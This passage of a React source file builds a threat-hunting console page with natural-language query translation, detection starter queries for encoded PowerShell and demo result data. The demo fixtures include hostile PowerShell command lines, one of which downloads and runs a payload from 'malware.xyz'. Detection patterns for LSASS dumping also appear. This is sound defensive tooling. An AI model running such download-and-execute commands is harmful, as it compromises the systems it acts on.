'use client';

/**
 * Threat Hunting workspace + natural-language hunt surface (T3.4).
 *
 * The /hunt page is the canonical NL-driven hunt experience — the legacy
 * /investigate route now redirects here. The view layers two modes on top
 * of the same Monaco editor + results panel:
 *
 *   1. **NL hero** (visible on first load when no NL query has been
 *      issued and no saved hunt is selected): tagline + 3 example-query
 *      pills + a free-form NL input. Clicking a pill or submitting the
 *      input calls /api/v1/nl-query/translate, populates the editor with
 *      the generated ES|QL, and runs the hunt automatically.
 *
 *   2. **SIEM analyst mode**: Monaco editor with KQL / Lucene / SQL /
 *      ES|QL tabs, time-range picker, results table with severity
 *      tinting, copy-to-clipboard, pivot-to-graph, and demo fallback.
 *
 * The right rail shows persisted saved hunts (savedHuntsApi) with
 * re-run + delete actions; we deliberately render this list in addition
 * to the legacy "Saved searches" sidebar so analysts can save either an
 * NL question or a hand-crafted query without losing either history.
 */

import { useEffect, useMemo, useRef, useState } from 'react';
import dynamic from 'next/dynamic';
import useSWR from 'swr';
import { clsx } from 'clsx';
import { format, formatDistanceToNow } from 'date-fns';
import { faIR } from 'date-fns/locale';
import toast from 'react-hot-toast';
import {
  huntApi,
  nlQueryApi,
  savedHuntsApi,
  type AlertSeverity,
  type HuntQuery,
  type HuntResponse,
  type HuntResult,
  type SavedHunt,
  type SavedSearch,
} from '@/lib/api';
import { Skeleton } from '@/components/ui/Skeleton';
import { ErrorState } from '@/components/ui/ErrorState';
import { EmptyState } from '@/components/ui/EmptyState';
import { useLocale } from '@/components/i18n/LocaleProvider';
import { demoFallback } from '@/lib/demoFallback';
import {
  LLM_CREDENTIAL_UNREADABLE,
  isLlmNotConfigured,
  llmConfigErrorCode,
} from '@/lib/llmError';
import { LlmNotConfiguredCard } from '@/components/ai-estate/LlmNotConfiguredCard';

// Monaco is heavy and SSR-incompatible; load it client-side only.
const MonacoEditor = dynamic(
  () => import('@monaco-editor/react').then((mod) => mod.default),
  { ssr: false, loading: () => <Skeleton className="h-64 w-full rounded-lg" /> },
);

// ─── Constants ────────────────────────────────────────────────────────────────

type Lang = NonNullable<HuntQuery['language']>;

const LANGS: Array<{ id: Lang; label: string; monaco: string }> = [
  { id: 'kql', label: 'KQL', monaco: 'plaintext' },
  { id: 'lucene', label: 'Lucene', monaco: 'plaintext' },
  { id: 'sql', label: 'SQL', monaco: 'sql' },
  { id: 'esql', label: 'ES|QL', monaco: 'plaintext' },
];

const TIME_PRESETS: Array<{ id: string; labelKey: string; ms: number }> = [
  { id: '15m', labelKey: 'hunt.last15m', ms: 15 * 60 * 1000 },
  { id: '1h', labelKey: 'hunt.last1h', ms: 60 * 60 * 1000 },
  { id: '24h', labelKey: 'hunt.last24h', ms: 24 * 60 * 60 * 1000 },
  { id: '7d', labelKey: 'hunt.last7d', ms: 7 * 24 * 60 * 60 * 1000 },
  { id: '30d', labelKey: 'hunt.last30d', ms: 30 * 24 * 60 * 60 * 1000 },
];

/**
 * Three example questions shown as clickable pills on the empty hero
 * block. They double as ground-truth canaries for the NL translator —
 * if any of these stop returning a parseable ES|QL response we want CI
 * to fail loudly. Keep them tight, varied across data sources, and
 * vendor-neutral. Labels are resolved via t() at render time.
 */
const NL_EXAMPLE_PILL_KEYS: ReadonlyArray<{ id: string; labelKey: string }> = [
  { id: 'iran', labelKey: 'hunt.pillIran' },
  { id: 'iam', labelKey: 'hunt.pillIam' },
  { id: 'github', labelKey: 'hunt.pillGithub' },
] as const;

const STARTERS: Record<Lang, string> = {
  kql:
`// Find suspicious PowerShell with encoded payloads
process where process.name == "powershell.exe"
  and (process.command_line like~ "*-enc*"
       or process.command_line like~ "*IEX*"
       or process.command_line like~ "*DownloadString*")
| extend host=host.name, user=user.name
| project @timestamp, host, user, process.command_line
| sort @timestamp desc`,
  lucene:
`process.name:"powershell.exe" AND
  (process.command_line:*-enc* OR
   process.command_line:*IEX* OR
   process.command_line:*DownloadString*)`,
  sql:
`SELECT
  event_time, host_name, user_name, command_line
FROM events
WHERE process_name = 'powershell.exe'
  AND (command_line ILIKE '%-enc%'
    OR command_line ILIKE '%IEX%'
    OR command_line ILIKE '%DownloadString%')
ORDER BY event_time DESC
LIMIT 200`,
  esql:
`FROM events
| WHERE process.name == "powershell.exe"
  AND (process.command_line LIKE "*-enc*"
    OR process.command_line LIKE "*IEX*"
    OR process.command_line LIKE "*DownloadString*")
| KEEP @timestamp, host.name, user.name, process.command_line
| SORT @timestamp DESC
| LIMIT 200`,
};

// ─── Demo fallback ────────────────────────────────────────────────────────────

// Deterministic timestamps — no Date.now() to avoid SSR hydration mismatches.
const DEMO_RESULTS: HuntResult[] = [
  {
    id: 'r-001',
    eventType: 'ProcessCreation',
    timestamp: '2026-05-06T11:48:00Z',
    source: 'crowdstrike',
    severity: 'high',
    fields: {
      host: 'WORKSTATION-042',
      user: 'john.doe',
      'process.name': 'powershell.exe',
      'process.command_line':
        'powershell.exe -nop -w hidden -enc JABXAGUAYgBDA...',
      'process.parent.name': 'EXCEL.EXE',
    },
    highlights: ['powershell.exe -nop -w hidden -enc'],
  },
  {
    id: 'r-002',
    eventType: 'ProcessCreation',
    timestamp: '2026-05-06T11:19:00Z',
    source: 'defender',
    severity: 'critical',
    fields: {
      host: 'SERVER-DC01',
      user: 'svc_admin',
      'process.name': 'powershell.exe',
      'process.command_line':
        "powershell.exe -nop -c \"IEX (New-Object Net.WebClient).DownloadString('http://malware.xyz/payload')\"",
      'network.destination.ip': '185.220.101.45',
    },
    highlights: ['IEX (New-Object Net.WebClient).DownloadString'],
  },
  {
    id: 'r-003',
    eventType: 'ProcessCreation',
    timestamp: '2026-05-06T10:00:00Z',
    source: 'splunk',
    severity: 'medium',
    fields: {
      host: 'WORKSTATION-019',
      user: 'maria.lin',
      'process.name': 'powershell.exe',
      'process.command_line':
        'powershell.exe -ExecutionPolicy Bypass -File C:\\Users\\maria.lin\\setup.ps1',
    },
    highlights: [],
  },
];

const DEMO_SAVED: SavedSearch[] = [
  {
    id: 'demo-1',
    name: 'Encoded PowerShell',
    query: STARTERS.kql,
    language: 'kql',
    createdAt: '2026-05-04T12:00:00Z',
    pinned: true,
  },
  {
    id: 'demo-2',
    name: 'LSASS access attempts',
    query:
`process where process.name in ("procdump.exe", "procdump64.exe")
  and process.command_line like~ "*lsass*"`,
    language: 'kql',
    createdAt: '2026-05-01T12:00:00Z',
  },
  {
    id: 'demo-3',
    name: 'Outbound connections to TOR exits',
    query:
`network where network.direction == "outbound"
  and network.destination.ip in <tor_exit_nodes>`,
    language: 'kql',
    createdAt: '2026-04-27T12:00:00Z',
  },
];

// ─── Helpers ──────────────────────────────────────────────────────────────────

const SEVERITY_BADGE: Record<AlertSeverity, string> = {
  critical: 'bg-red-500/15 text-red-700 ring-red-500/30 dark:text-red-300',
  high: 'bg-orange-500/15 text-orange-700 ring-orange-500/30 dark:text-orange-300',
  medium: 'bg-yellow-500/15 text-yellow-800 ring-yellow-500/30 dark:text-yellow-300',
  low: 'bg-blue-500/15 text-blue-700 ring-blue-500/30 dark:text-blue-300',
  info: 'bg-slate-500/15 text-fg-secondary ring-surface-border',
};

function severityClass(s?: AlertSeverity) {
  return s ? SEVERITY_BADGE[s] : 'bg-slate-500/15 text-fg-secondary ring-surface-border';
}

function copyToClipboard(text: string, successMessage: string) {
  if (typeof navigator === 'undefined' || !navigator.clipboard) return;
  void navigator.clipboard.writeText(text).then(() => toast.success(successMessage));
}

function relativeWhen(iso: string, locale: string): string {
  return formatDistanceToNow(new Date(iso), {
    addSuffix: true,
    locale: locale === 'fa' ? faIR : undefined,
  });
}

// ─── NL hero block ───────────────────────────────────────────────────────────

interface NLHeroProps {
  /** Currently-buffered NL question (controlled). */
  value: string;
  onChange: (next: string) => void;
  /** Submit the current value (or a clicked pill). */
  onSubmit: (question: string) => void;
  /** True while the translator request is in flight. */
  pending: boolean;
}

/**
 * Tagline + 3 example pills + free-form NL input.
 *
 * Clicking a pill *immediately* submits the query (skips the input
 * field) so the dwell time from "I want to ask the system something" to
 * "I see results" stays sub-second on a warm cache. Submitting the
 * input also requires the user to press Enter or click the button — we
 * intentionally don't translate-on-keypress because the deterministic
 * translator does real work and we don't want to thrash the API.
 */
function NLHero({ value, onChange, onSubmit, pending }: NLHeroProps) {
  const { t } = useLocale();
  const trimmed = value.trim();
  const pills = NL_EXAMPLE_PILL_KEYS.map((pill) => ({
    id: pill.id,
    label: t(pill.labelKey),
  }));

  return (
    <div className="overflow-hidden rounded-xl border border-emerald-500/25 bg-gradient-to-br from-emerald-500/10 via-surface-card to-surface-subtle p-6 shadow-sm">
      <div className="flex items-center gap-2 text-xs font-semibold tracking-wider text-emerald-700 [[data-theme=dark]_&]:text-emerald-400">
        <svg className="h-3.5 w-3.5" fill="currentColor" viewBox="0 0 20 20" aria-hidden>
          <path d="M10 3.5a.75.75 0 01.75.75v.578l4.97 1.243a.75.75 0 01.531.97l-1.5 5.25a.75.75 0 01-.5.51l-3.501 1.167V16h2.5a.75.75 0 010 1.5h-6.5a.75.75 0 010-1.5h2.5v-2.032l-3.5-1.166a.75.75 0 01-.5-.51l-1.5-5.25a.75.75 0 01.53-.971l4.97-1.243V4.25A.75.75 0 0110 3.5z" />
        </svg>
        {t('hunt.brand')}
      </div>
      <h1 className="mt-2 text-2xl font-semibold tracking-tight text-fg-primary sm:text-3xl">
        {t('hunt.heroTitle')}
      </h1>
      <p className="mt-1.5 max-w-2xl text-sm text-fg-secondary">
        {t('hunt.heroBody')}
      </p>

      <form
        onSubmit={(e) => {
          e.preventDefault();
          if (trimmed) onSubmit(trimmed);
        }}
        className="mt-5 flex flex-col gap-2 sm:flex-row"
      >
        <label className="sr-only" htmlFor="hunt-nl-input">
          {t('hunt.ask')}
        </label>
        <div className="relative flex-1">
          <svg
            className="pointer-events-none absolute start-3 top-1/2 h-4 w-4 -translate-y-1/2 text-fg-muted"
            fill="none"
            viewBox="0 0 24 24"
            stroke="currentColor"
            aria-hidden
          >
            <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M21 21l-4.35-4.35m0 0a7.5 7.5 0 10-10.6 0 7.5 7.5 0 0010.6 0z" />
          </svg>
          <input
            id="hunt-nl-input"
            type="text"
            value={value}
            onChange={(e) => onChange(e.target.value)}
            placeholder={t('hunt.placeholder')}
            autoComplete="off"
            spellCheck={false}
            disabled={pending}
            className="w-full rounded-lg border border-surface-border bg-surface-base py-2.5 ps-9 pe-3 text-sm text-fg-primary placeholder:text-fg-muted focus:border-emerald-500/60 focus:outline-none focus:ring-2 focus:ring-emerald-500/20 disabled:opacity-60"
          />
        </div>
        <button
          type="submit"
          disabled={pending || !trimmed}
          className={clsx(
            'flex items-center justify-center gap-2 rounded-lg px-4 py-2 text-sm font-semibold transition-colors',
            pending || !trimmed
              ? 'cursor-not-allowed bg-surface-hover text-fg-muted'
              : 'bg-emerald-500 text-emerald-950 hover:bg-emerald-400',
          )}
        >
          {pending ? (
            <>
              <span className="h-3 w-3 animate-spin rounded-full border-2 border-emerald-950 border-t-transparent" />
              {t('hunt.translating')}
            </>
          ) : (
            <>{t('hunt.translateRun')}</>
          )}
        </button>
      </form>

      <div className="mt-5">
        <div className="text-[11px] tracking-wider text-fg-muted">
          {t('hunt.tryThese')}
        </div>
        <div className="mt-2 flex flex-wrap gap-2">
          {pills.map((pill) => (
            <button
              key={pill.id}
              type="button"
              onClick={() => onSubmit(pill.label)}
              disabled={pending}
              className={clsx(
                'group inline-flex items-center gap-2 rounded-full border border-surface-border bg-surface-card px-3 py-1.5 text-xs text-fg-primary transition-colors',
                pending
                  ? 'cursor-not-allowed opacity-60'
                  : 'hover:border-emerald-500/50 hover:bg-emerald-500/10 hover:text-emerald-800 [[data-theme=dark]_&]:hover:text-emerald-200',
              )}
            >
              <span
                className="h-1.5 w-1.5 rounded-full bg-emerald-500/70 group-hover:bg-emerald-500"
                aria-hidden
              />
              {pill.label}
            </button>
          ))}
        </div>
      </div>
    </div>
  );
}

// ─── Saved (NL) hunts panel ───────────────────────────────────────────────────

interface SavedHuntsPanelProps {
  items: SavedHunt[];
  isLoading: boolean;
  error: unknown;
  selectedId: string | null;
  /** Re-run the saved hunt: re-translate + populate editor + execute. */
  onRun: (hunt: SavedHunt) => void;
  onDelete: (hunt: SavedHunt) => void;
  onRetry: () => void;
}

function SavedHuntsPanel({
  items,
  isLoading,
  error,
  selectedId,
  onRun,
  onDelete,
  onRetry,
}: SavedHuntsPanelProps) {
  const { t, locale } = useLocale();

  if (isLoading) return <Skeleton className="h-32 w-full rounded-lg" />;
  if (error)
    return (
      <ErrorState
        title={t('hunt.savedHuntsLoadFailed')}
        error={error}
        onRetry={onRetry}
      />
    );
  if (items.length === 0)
    return (
      <EmptyState
        title={t('hunt.noSavedHunts')}
        description={t('hunt.noSavedHuntsHint')}
        className="border-0 bg-transparent px-3 py-6"
        headingLevel="h3"
      />
    );

  return (
    <ul className="divide-y divide-surface-border">
      {items.map((h) => (
        <li
          key={h.id}
          className={clsx(
            'group flex items-start gap-2 px-3 py-2.5 transition-colors',
            selectedId === h.id
              ? 'bg-emerald-500/5 border-s-2 border-s-emerald-500'
              : 'hover:bg-surface-muted',
          )}
        >
          <div className="min-w-0 flex-1">
            <div className="flex items-center gap-2">
              <span className="rounded border border-surface-border bg-surface-muted px-1.5 py-0.5 text-[10px] tracking-wide text-fg-secondary" dir="ltr">
                NL · {h.language}
              </span>
              {h.schedule && (
                <span
                  className="inline-flex items-center gap-1 rounded border border-amber-500/30 bg-amber-500/10 px-1.5 py-0.5 text-[10px] text-amber-700 dark:text-amber-300"
                  title={t('hunt.scheduledTitle', { schedule: h.schedule })}
                  dir="ltr"
                >
                  <svg className="h-2.5 w-2.5" fill="currentColor" viewBox="0 0 20 20" aria-hidden>
                    <path fillRule="evenodd" d="M10 18a8 8 0 100-16 8 8 0 000 16zm.75-13a.75.75 0 00-1.5 0v5c0 .2.08.39.22.53l3 3a.75.75 0 101.06-1.06l-2.78-2.78V5z" clipRule="evenodd" />
                  </svg>
                  {h.schedule}
                </span>
              )}
            </div>
            <p className="mt-1 truncate text-sm font-medium text-fg-primary" title={h.name}>
              {h.name}
            </p>
            <p className="mt-0.5 line-clamp-2 text-[11px] text-fg-muted" title={h.nl_query} dir="auto">
              {h.nl_query}
            </p>
            <p className="mt-1 text-[11px] text-fg-muted" suppressHydrationWarning>
              {h.last_run_at
                ? t('hunt.lastRun', { when: relativeWhen(h.last_run_at, locale) })
                : t('hunt.savedAt', { when: relativeWhen(h.created_at, locale) })}
            </p>
          </div>
          <div className="flex shrink-0 flex-col gap-1">
            <button
              onClick={() => onRun(h)}
              className="inline-flex items-center gap-1 rounded-md border border-emerald-500/30 bg-emerald-500/10 px-2 py-1 text-[11px] font-medium text-emerald-700 transition-colors hover:border-emerald-500/60 hover:bg-emerald-500/20 dark:text-emerald-300"
              title={t('hunt.reRunTitle')}
            >
              ▶ {t('hunt.runAgain')}
            </button>
            <button
              onClick={() => onDelete(h)}
              className="rounded-md p-1 text-fg-muted opacity-0 transition-all hover:bg-red-500/10 hover:text-red-500 group-hover:opacity-100"
              title={t('hunt.delete')}
              aria-label={`${t('hunt.delete')} ${h.name}`}
            >
              <svg className="h-3.5 w-3.5" fill="none" viewBox="0 0 24 24" stroke="currentColor">
                <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M14.74 9l-.346 9m-4.788 0L9.26 9m9.968-3.21c.342.052.682.107 1.022.166m-1.022-.165L18.16 19.673a2.25 2.25 0 01-2.244 2.077H8.084a2.25 2.25 0 01-2.244-2.077L4.772 5.79m14.456 0a48.108 48.108 0 00-3.478-.397m-12 .562c.34-.059.68-.114 1.022-.165m0 0a48.11 48.11 0 013.478-.397m7.5 0v-.916c0-1.18-.91-2.164-2.09-2.201a51.964 51.964 0 00-3.32 0c-1.18.037-2.09 1.022-2.09 2.201v.916m7.5 0a48.667 48.667 0 00-7.5 0" />
              </svg>
            </button>
          </div>
        </li>
      ))}
    </ul>
  );
}

// ─── Saved (legacy raw-query) searches sidebar ────────────────────────────────

interface SavedListProps {
  items: SavedSearch[];
  isLoading: boolean;
  error: unknown;
  selectedId: string | null;
  onSelect: (s: SavedSearch) => void;
  onDelete: (id: string) => void;
  onRetry: () => void;
}

function SavedList({
  items,
  isLoading,
  error,
  selectedId,
  onSelect,
  onDelete,
  onRetry,
}: SavedListProps) {
  const { t, locale } = useLocale();

  if (isLoading) return <Skeleton className="h-32 w-full rounded-lg" />;
  if (error)
    return (
      <ErrorState
        title={t('hunt.savedSearchesLoadFailed')}
        error={error}
        onRetry={onRetry}
      />
    );
  if (items.length === 0)
    return (
      <EmptyState
        title={t('hunt.noSavedSearches')}
        description={t('hunt.noSavedSearchesHint')}
        className="border-0 bg-transparent px-3 py-6"
        headingLevel="h3"
      />
    );

  return (
    <ul className="divide-y divide-surface-border">
      {items.map((s) => (
        <li
          key={s.id}
          className={clsx(
            'group flex items-start gap-2 px-3 py-2.5 transition-colors',
            selectedId === s.id
              ? 'bg-emerald-500/5 border-s-2 border-s-emerald-500'
              : 'hover:bg-surface-muted',
          )}
        >
          <button
            onClick={() => onSelect(s)}
            className="flex-1 text-start"
          >
            <div className="flex items-center gap-2">
              <span className="rounded border border-surface-border bg-surface-muted px-1.5 py-0.5 text-[10px] tracking-wide text-fg-secondary" dir="ltr">
                {s.language}
              </span>
              {s.pinned && (
                <span className="text-[10px] text-amber-700 dark:text-amber-300">{t('hunt.pinned')}</span>
              )}
            </div>
            <p className="mt-1 truncate text-sm text-fg-primary">{s.name}</p>
            <p className="mt-0.5 text-[11px] text-fg-muted" suppressHydrationWarning>
              {t('hunt.savedAt', { when: relativeWhen(s.createdAt, locale) })}
            </p>
          </button>
          <button
            onClick={() => onDelete(s.id)}
            className="rounded-md p-1 text-fg-muted opacity-0 transition-all hover:bg-red-500/10 hover:text-red-500 group-hover:opacity-100"
            title={t('hunt.delete')}
            aria-label={t('hunt.delete')}
          >
            <svg className="h-3.5 w-3.5" fill="none" viewBox="0 0 24 24" stroke="currentColor">
              <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M14.74 9l-.346 9m-4.788 0L9.26 9m9.968-3.21c.342.052.682.107 1.022.166m-1.022-.165L18.16 19.673a2.25 2.25 0 01-2.244 2.077H8.084a2.25 2.25 0 01-2.244-2.077L4.772 5.79m14.456 0a48.108 48.108 0 00-3.478-.397m-12 .562c.34-.059.68-.114 1.022-.165m0 0a48.11 48.11 0 013.478-.397m7.5 0v-.916c0-1.18-.91-2.164-2.09-2.201a51.964 51.964 0 00-3.32 0c-1.18.037-2.09 1.022-2.09 2.201v.916m7.5 0a48.667 48.667 0 00-7.5 0" />
            </svg>
          </button>
        </li>
      ))}
    </ul>
  );
}

// ─── Result row ───────────────────────────────────────────────────────────────

function ResultRow({ result }: { result: HuntResult }) {
  const { t } = useLocale();
  const [open, setOpen] = useState(false);
  const fieldEntries = useMemo(
    () => Object.entries(result.fields),
    [result.fields],
  );
  const summaryFields = ['host', 'user', 'process.name', 'process.command_line'];
  const summary = summaryFields
    .map((k) => [k, result.fields[k]] as const)
    .filter(([, v]) => v != null && v !== '');

  return (
    <li className="border-b border-surface-border last:border-b-0">
      <button
        onClick={() => setOpen((v) => !v)}
        className="flex w-full items-start gap-3 px-4 py-3 text-start transition-colors hover:bg-surface-muted"
      >
        <span
          className={clsx(
            'mt-0.5 inline-flex flex-none items-center rounded px-1.5 py-0.5 text-[10px] font-semibold uppercase ring-1',
            severityClass(result.severity),
          )}
        >
          {result.severity ?? 'event'}
        </span>
        <div className="min-w-0 flex-1">
          <div className="flex flex-wrap items-center gap-x-2 gap-y-0.5 text-xs text-fg-muted">
            <span className="font-mono text-fg-secondary" suppressHydrationWarning>
              {format(new Date(result.timestamp), 'MMM dd HH:mm:ss')}
            </span>
            <span className="text-fg-muted">·</span>
            <span className="rounded bg-surface-muted px-1.5 py-0.5 text-[10px] text-fg-muted">
              {result.source}
            </span>
            {summary.map(([k, v]) => (
              <span key={k} className="truncate text-fg-muted">
                <span className="text-emerald-600 dark:text-emerald-400">{k}=</span>
                <span className="text-fg-secondary">{String(v)}</span>
              </span>
            ))}
          </div>
        </div>
        <svg
          className={clsx(
            'h-4 w-4 flex-none text-fg-muted transition-transform',
            open && 'rotate-180',
          )}
          fill="none"
          viewBox="0 0 24 24"
          stroke="currentColor"
        >
          <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M19.5 8.25l-7.5 7.5-7.5-7.5" />
        </svg>
      </button>
      {open && (
        <div className="border-t border-surface-border bg-surface-muted px-4 py-3">
          <div className="grid grid-cols-1 gap-1 sm:grid-cols-2">
            {fieldEntries.map(([k, v]) => (
              <div key={k} className="flex min-w-0 gap-2 text-xs">
                <span className="flex-none font-mono text-emerald-600 dark:text-emerald-400">{k}</span>
                <span className="truncate font-mono text-fg-secondary">
                  {typeof v === 'object' ? JSON.stringify(v) : String(v)}
                </span>
              </div>
            ))}
          </div>
          <div className="mt-3 flex flex-wrap items-center gap-2">
            <button
              onClick={() =>
                copyToClipboard(JSON.stringify(result.fields, null, 2), t('hunt.copied'))
              }
              className="rounded border border-surface-border bg-surface-card px-2 py-1 text-[11px] text-fg-secondary transition-colors hover:bg-surface-muted"
            >
              {t('hunt.copyJson')}
            </button>
            <button
              onClick={() => {
                const host = result.fields.host;
                const url = host ? `/graph?entity=${encodeURIComponent(String(host))}` : '/graph';
                window.location.href = url;
              }}
              className="rounded border border-surface-border bg-surface-card px-2 py-1 text-[11px] text-fg-secondary transition-colors hover:bg-surface-muted"
            >
              {t('hunt.pivotGraph')}
            </button>
          </div>
        </div>
      )}
    </li>
  );
}

// ─── Main view ────────────────────────────────────────────────────────────────

export function HuntView() {
  const { t } = useLocale();
  const [language, setLanguage] = useState<Lang>('kql');
  const [query, setQuery] = useState<string>(STARTERS.kql);
  const [preset, setPreset] = useState<string>('24h');
  const [running, setRunning] = useState(false);
  const [results, setResults] = useState<HuntResponse | null>(null);
  const [runError, setRunError] = useState<unknown>(null);
  const [activeSavedId, setActiveSavedId] = useState<string | null>(null);
  const [activeSavedHuntId, setActiveSavedHuntId] = useState<string | null>(null);
  const editorRef = useRef<unknown>(null);
  /**
   * What the backend said these results are: a lake read (`live`), a read
   * that could not run (`unavailable`), or the console's own demo-gated
   * fallback (`sample`).
   *
   * Deliberately not a demo flag. This used to be `demoMode`, a local
   * `useState(false)` flipped to `true` by a fetch failure, which made the
   * page substitute invented telemetry precisely when the backend was
   * unhealthy — the moment a reader is least able to tell. Whether sample
   * data may render at all is `canUseDemoData()`, a property of the build.
   *
   * Three states rather than two because the backend stopped fabricating:
   * `unavailable` with zero hits is not the same screen as `live` with zero
   * hits, and badging the first "Sample data" would claim events exist that
   * nothing produced.
   */
  const [resultSource, setResultSource] = useState<'live' | 'sample' | 'unavailable'>('live');
  // Reason the results are not live, surfaced verbatim from the backend so
  // the console never has to guess why it is showing sample data.
  const [sampleNotice, setSampleNotice] = useState<string | null>(null);

  // Natural-language hero state.
  const [nlInput, setNlInput] = useState('');
  const [llmConfigError, setLlmConfigError] = useState<string | null>(null);
  /** The most recent NL question that was translated; drives the
   *  "Save" behavior so the user can persist either the raw query they
   *  edited or the original question they asked. */
  const [nlSubmittedQuery, setNlSubmittedQuery] = useState<string | null>(null);
  const [nlExplanation, setNlExplanation] = useState<string | null>(null);
  const [nlPending, setNlPending] = useState(false);
  /** Hides the hero block once the user has either issued an NL query
   *  or selected a saved hunt; click "Ask another question" to bring it
   *  back. */
  const [heroDismissed, setHeroDismissed] = useState(false);

  const savedState = useSWR<SavedSearch[]>(
    'hunt.saved',
    async () => (await huntApi.listSaved()).searches,
    {
      revalidateOnFocus: false,
      shouldRetryOnError: false,
    },
  );

  const savedHuntsState = useSWR<SavedHunt[]>(
    'hunt.saved-hunts',
    () => savedHuntsApi.list(),
    {
      revalidateOnFocus: false,
      shouldRetryOnError: false,
    },
  );

  // The hosted demo has no backend, so it substitutes a sample list. Every
  // other deployment shows the error: three saved hunts nobody saved are
  // indistinguishable from three the tenant did save.
  const sampleSaved = demoFallback(DEMO_SAVED);
  const savedItems: SavedSearch[] = savedState.data ?? sampleSaved ?? [];
  const savedError = sampleSaved ? undefined : savedState.error;
  const savedHuntsItems: SavedHunt[] = savedHuntsState.data ?? [];
  const savedHuntsError = savedHuntsState.error;

  // Switch starter when language changes if user hasn't customized.
  const lastStarter = useRef(STARTERS[language]);
  useEffect(() => {
    if (query === lastStarter.current) {
      setQuery(STARTERS[language]);
      lastStarter.current = STARTERS[language];
    }
  }, [language]); // eslint-disable-line react-hooks/exhaustive-deps

  /**
   * Translate an NL question via /api/v1/nl-query/translate, populate
   * the editor with the ES|QL translation, and immediately invoke the
   * hunt runner. Any failure surfaces as a toast and falls back to the
   * legacy demo-data path so the UI never strands the user with a blank
   * screen — the goal of the /hunt page is "ask a question, see
   * something" within 5 seconds, even when the backend can't actually
   * answer.
   */
  const submitNLQuery = async (question: string) => {
    const cleaned = question.trim();
    if (!cleaned) return;

    setNlInput(cleaned);
    setNlPending(true);
    setHeroDismissed(true);
    setActiveSavedId(null);
    setActiveSavedHuntId(null);
    setRunError(null);

    let translatedEsql = '';
    let explanation = '';
    try {
      const translated = await nlQueryApi.translate({ question: cleaned });
      translatedEsql = translated.esql || '';
      explanation = translated.explanation || '';
      setLanguage('esql');
      setQuery(translatedEsql || `// Could not translate: ${cleaned}`);
      lastStarter.current = ''; // user-controlled now
      setNlSubmittedQuery(cleaned);
      setNlExplanation(explanation || null);
    } catch (err) {
      // The translator could not turn this into a query. Ask the hunting
      // agent to plan one instead, rather than leaving the analyst with a
      // toast and an empty editor.
      //
      // This is also what takes `services/agents/app/hunt/agent.py` off
      // the unreachable list on the console side: its only importer
      // repo-wide used to be its own test.
      console.error('NL translate failed', err);
      setNlSubmittedQuery(cleaned);
      setNlExplanation(null);
      try {
        const hunted = await huntApi.runAgentHunt(cleaned);
        setLlmConfigError(null);
        if (!hunted.checked) {
          // `checked: false` is not "found nothing". Say which it was.
          toast.error(
            hunted.unavailable_reason ?? t('hunt.runFailedNotEstate'),
          );
        } else {
          setNlExplanation(
            hunted.matches.length > 0
              ? t('hunt.agentMatched', { count: hunted.matches.length })
              : t('hunt.agentNothingMatched'),
          );
          if (hunted.refusals.length > 0) {
            // Shown rather than swallowed: a plan the validator would not
            // run is information, and the model never writes a query
            // directly — it picks from a vocabulary.
            toast(`The planner declined ${hunted.refusals.length} plan(s). See the console log.`);
            console.info('hunt.refusals', hunted.refusals);
          }
        }
      } catch (agentErr) {
        console.error('agent hunt failed', agentErr);
        if (isLlmNotConfigured(agentErr)) {
          const code = llmConfigErrorCode(agentErr);
          const msg =
            code === LLM_CREDENTIAL_UNREADABLE
              ? t('aiEstate.connection.llmCredentialUnreadable')
              : t('aiEstate.connection.llmNotConfigured');
          setLlmConfigError(msg);
          toast.error(msg);
        } else {
          setLlmConfigError(null);
          toast.error(t('hunt.couldNotTranslate'));
        }
      }
    } finally {
      setNlPending(false);
    }

    // Run the hunt regardless of translate outcome: the editor holds
    // whatever the translator managed, and a failed run reports itself.
    void runHunt({
      languageOverride: 'esql',
      queryOverride: translatedEsql || query,
    });
  };

  const runHunt = async (
    overrides?: { languageOverride?: Lang; queryOverride?: string },
  ) => {
    setRunning(true);
    setResults(null);
    setRunError(null);

    const presetCfg = TIME_PRESETS.find((p) => p.id === preset);
    const endTime = new Date();
    const startTime = presetCfg
      ? new Date(endTime.getTime() - presetCfg.ms)
      : undefined;

    const lang = overrides?.languageOverride ?? language;
    const q = overrides?.queryOverride ?? query;

    try {
      const res = await huntApi.search({
        query: q,
        language: lang,
        startTime: startTime?.toISOString(),
        endTime: endTime.toISOString(),
        limit: 200,
      });
      setResults(res);
      // A 200 is not the same as real data. The search endpoint currently
      // generates illustrative events rather than querying the lake, and says
      // so with `source: "sample"` — trusting the status code alone is how a
      // green "Live backend" pill ended up sitting over fabricated telemetry.
      //
      // These used to be inline `(res as { source?: string })` casts, because
      // the declared type carried neither field. The cast was the tell.
      // Keyed on the declared source alone. `|| Boolean(res.notice)` was
      // safe while every response was synthetic, and is wrong now that a
      // real lake answer can carry a caveat about the query language: it
      // would badge genuine telemetry "Sample data".
      setResultSource(res.source);
      setSampleNotice(res.notice);
    } catch (err) {
      setRunError(err);
      const sample = demoFallback(DEMO_RESULTS);
      if (sample) {
        // The hosted demo has no lake to query.
        const notice = t('hunt.sampleDisclaimer');
        setResults({
          query: q,
          total: sample.length,
          // No query ran, so there is no latency to publish. This was
          // `took: 0`, which is the same claim as the `took: 42` removed
          // before it with a humbler number — a measurement of something
          // nobody measured, rendered beside a real hit count.
          tookMs: null,
          hits: sample,
          source: 'sample',
          notice,
        });
        setResultSource('sample');
        setSampleNotice(notice);
        return;
      }
      // Everywhere else a failed hunt reads as a failed hunt. The old branch
      // published three detections on named hosts plus `took: 42` — a query
      // latency for a query that never ran, rendered in the same line as a
      // real measurement.
      setResults(null);
      setResultSource('live');
      setSampleNotice(null);
      toast.error(t('hunt.huntFailedNoResults'));
    } finally {
      setRunning(false);
    }
  };

  const handleRun = () => void runHunt();

  const handleSaveSearch = async () => {
    const name = window.prompt(t('hunt.nameSearchPrompt'));
    if (!name?.trim()) return;
    try {
      const saved = await huntApi.saveSearch({
        name: name.trim(),
        query,
        language,
      });
      toast.success(t('hunt.savedNamed', { name: saved.name }));
      void savedState.mutate();
    } catch (err) {
      console.error(err);
      toast.error(t('hunt.couldNotSaveSearch'));
    }
  };

  /**
   * Save the most recent NL question (preferred when present) or fall
   * back to the editor contents as a raw-query save. Two distinct
   * stores deliberately — see the SavedHuntsPanel docstring.
   */
  const handleSaveNLHunt = async () => {
    if (!nlSubmittedQuery) {
